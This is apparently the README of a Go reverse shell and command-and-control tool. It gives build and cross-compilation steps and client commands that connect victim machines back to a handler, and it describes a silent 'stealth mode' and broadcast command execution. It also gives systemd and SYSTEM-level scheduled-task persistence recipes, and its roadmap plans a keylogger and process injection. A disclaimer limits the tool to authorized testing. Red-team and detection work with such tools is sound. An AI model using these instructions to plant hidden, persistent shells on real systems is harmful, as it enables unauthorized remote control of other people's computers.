# 🐚 Go - Advanced Reverse Shell

A powerful, feature-rich reverse shell written in Go with multi-client management, persistent navigation, and cross-platform support.

[![Go Version](https://img.shields.io/badge/Go-1.16+-00ADD8?style=flat&logo=go)](https://golang.org)
[![License](https://img.shields.io/badge/license-MIT-blue.svg)](LICENSE)
[![Platform](https://img.shields.io/badge/platform-Windows%20%7C%20Linux%20%7C%20macOS-lightgrey)](https://github.com)

![Demo](demo/foto.png)


## ⚠️ Legal Disclaimer

**FOR EDUCATIONAL AND AUTHORIZED TESTING PURPOSES ONLY**

This tool is provided for educational purposes, security research, and authorized penetration testing only. Unauthorized access to computer systems is illegal. Users are responsible for complying with all applicable laws. The authors assume no liability for misuse or damage caused by this tool.

## ✨ Features

### Server (Handler)

- 🔌 **Multi-Client Management** - Handle multiple reverse shells simultaneously
- 🎯 **Smart Shell Detection** - Automatically detects PowerShell, CMD, and Bash
- 📡 **Dynamic Listeners** - Start/stop listeners on any port at runtime
- 🔒 **TLS/SSL Support** - Encrypted connections with certificate support
- 💾 **Buffered Output** - View missed output from backgrounded shells
- 🔄 **Keep-Alive Mechanism** - Automatic connection health monitoring
- 🎨 **Colorized Interface** - Beautiful terminal UI with syntax highlighting
- 📊 **Shell Status Tracking** - Real-time monitoring of connection states
- 🎯 **Broadcast Commands** - Execute commands on all active shells
- 🧹 **Cleanup Tools** - Remove dead shells and manage resources

### Client

- 🔄 **Auto-Reconnect** - Persistent connection with configurable retry
- 📂 **Stateful Navigation** - Persistent directory changes across commands
- 🖥️ **Cross-Platform** - Windows (CMD/PowerShell), Linux, macOS support
- 🔒 **TLS Support** - Encrypted communication option
- 🎭 **Stealth Mode** - Silent operation without console output
- ⚡ **Low Footprint** - Minimal resource usage
- 🛠️ **Native Commands** - Built-in `cd` and `pwd` support

## 📦 Installation

### Prerequisites

- Go 1.16 or higher
- Network connectivity between client and server

### Building from Source

```bash
# Clone the repository
git clone https://github.com/yourusername/goshell.git
cd goshell

# Build the server (handler)
cd server
go build -o shell-handler main.go

# Build the client
cd ../client
go build -o client main.go
```

### Cross-Compilation

**Build for multiple platforms:**

```bash
# Windows 64-bit
GOOS=windows GOARCH=amd64 go build -o client.exe client.go

# Linux 64-bit
GOOS=linux GOARCH=amd64 go build -o client client.go

# macOS 64-bit (Intel)
GOOS=darwin GOARCH=amd64 go build -o client client.go

# macOS ARM64 (M1/M2)
GOOS=darwin GOARCH=arm64 go build -o client client.go

# Optimized build (smaller binary)
go build -ldflags="-s -w" -o client client.go
```

## 🚀 Quick Start

### 1. Start the Server

```bash
# Start with no listeners (add them at runtime)
./shell-handler

# Start with a single listener
./shell-handler 4444

# Start with multiple listeners
./shell-handler 4444,8080,443
```

### 2. Deploy the Client

```bash
# Connect to default (127.0.0.1:4444)
./client

# Connect to specific host and port
./client 192.168.1.100 4444

# Connect with TLS encryption
./client 192.168.1.100 443 tls

# Connect without auto-reconnect
./client 192.168.1.100 4444 no-tls no-reconnect

# Stealth mode (silent execution)
./client -s
```

### 3. Manage Shells

```bash
# List all connected shells
handler> list

# Interact with a specific shell
handler> interact 1

# Execute command on all shells
handler> exec-all whoami

# View buffered output
handler> output 1

# Background a shell (while interacting)
shell> background

# Kill a shell
handler> kill 1
```

## 📖 Usage Guide

### Server Commands

| Command                    | Description               | Example                          |
| -------------------------- | ------------------------- | -------------------------------- |
| `list` / `ls`              | List all connected shells | `list`                           |
| `interact <id>` / `i <id>` | Interact with a shell     | `interact 1`                     |
| `output <id>` / `o <id>`   | View buffered output      | `output 2`                       |
| `listen <port>`            | Start listener(s)         | `listen 4444` or `listen 80,443` |
| `stop-listen <port>`       | Stop listener(s)          | `stop-listen 4444`               |
| `listeners`                | Show active listeners     | `listeners`                      |
| `exec-all <cmd>`           | Execute on all shells     | `exec-all whoami`                |
| `kill <id>`                | Kill a shell connection   | `kill 1`                         |
| `cleanup`                  | Remove dead shells        | `cleanup`                        |
| `clear` / `cls`            | Clear screen              | `clear`                          |
| `help` / `?`               | Show help                 | `help`                           |
| `exit` / `quit`            | Exit handler              | `exit`                           |

### Shell Interaction Commands

| Command             | Description                      |
| ------------------- | -------------------------------- |
| `background` / `bg` | Background shell (keeps running) |
| `exit`              | Close the shell connection       |
| `cd <directory>`    | Change directory (persistent)    |
| `pwd`               | Print working directory          |

### Client Arguments

```bash
./client [host] [port] [tls] [no-reconnect]
```

- **host**: Server IP address (default: 127.0.0.1)
- **port**: Server port (default: 4444)
- **tls**: Enable TLS encryption (optional)
- **no-reconnect**: Disable auto-reconnect (optional)

## 🎯 Use Cases

### Penetration Testing

- Remote system access during authorized security assessments
- Post-exploitation command and control
- Network pivoting and lateral movement

### Red Team Operations

- Simulating advanced persistent threats (APT)
- Testing detection and response capabilities
- Security awareness training scenarios

### System Administration

- Remote troubleshooting and maintenance
- Automated script deployment
- Emergency access to systems

### Security Research

- Malware behavior analysis
- Defense mechanism testing
- Intrusion detection system (IDS) validation

## 🔒 Security Features

- **TLS Encryption**: Optional encrypted communication channel
- **Certificate Support**: Custom SSL/TLS certificates
- **Connection Timeouts**: Automatic cleanup of dead connections
- **Keep-Alive**: Heartbeat mechanism for connection health
- **Stateful Sessions**: Maintains context between commands

## 🛠️ Advanced Configuration

### TLS Setup

**Generate self-signed certificate:**

```bash
# Generate certificate and key
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes

# Start server with TLS
./shell-handler --tls --cert cert.pem --key key.pem 443
```

### Persistence Configuration

**Linux (systemd):**

```bash
# Create service file
sudo nano /etc/systemd/system/client.service

[Unit]
Description=Client Service
After=network.target

[Service]
ExecStart=/path/to/client 192.168.1.100 4444
Restart=always
User=nobody

[Install]
WantedBy=multi-user.target

# Enable and start
sudo systemctl enable client.service
sudo systemctl start client.service
```

**Windows (Task Scheduler):**

```powershell
# Create scheduled task that runs at startup
schtasks /create /tn "Client" /tr "C:\path\to\client.exe" /sc onstart /ru SYSTEM
```

## 📊 Architecture

```
┌─────────────────┐         ┌─────────────────┐
│                 │         │                 │
│  Shell Handler  │◄────────┤    Client 1     │
│    (Server)     │         │                 │
│                 │         └─────────────────┘
│  • Multi-client │
│  • Port manager │         ┌─────────────────┐
│  • TLS support  │         │                 │
│  • Keep-alive   │◄────────┤    Client 2     │
│                 │         │                 │
└─────────────────┘         └─────────────────┘
        ▲
        │                   ┌─────────────────┐
        │                   │                 │
        └───────────────────┤    Client N     │
                            │                 │
                            └─────────────────┘
```

## 🤝 Contributing

Contributions are welcome! Please feel free to submit a Pull Request. For major changes, please open an issue first to discuss what you would like to change.

1. Fork the repository
2. Create your feature branch (`git checkout -b feature/AmazingFeature`)
3. Commit your changes (`git commit -m 'Add some AmazingFeature'`)
4. Push to the branch (`git push origin feature/AmazingFeature`)
5. Open a Pull Request

## 🙏 Acknowledgments

- Inspired by various penetration testing tools
- Built with Go's powerful networking capabilities
- Thanks to the security research community

## ⚖️ Ethical Use

This tool should only be used in accordance with applicable laws and regulations. Always obtain proper authorization before testing systems you do not own. Unauthorized access to computer systems is a crime in most jurisdictions.

---

**Remember**: With great power comes great responsibility. Use this tool ethically and legally.

## 🔮 Roadmap

- [ ] Web-based GUI interface
- [ ] File upload/download capabilities
- [ ] Screenshot capture
- [ ] Keylogger module
- [ ] Process injection support
- [ ] Multi-hop proxy support
- [ ] Database logging
- [ ] Plugin system

---
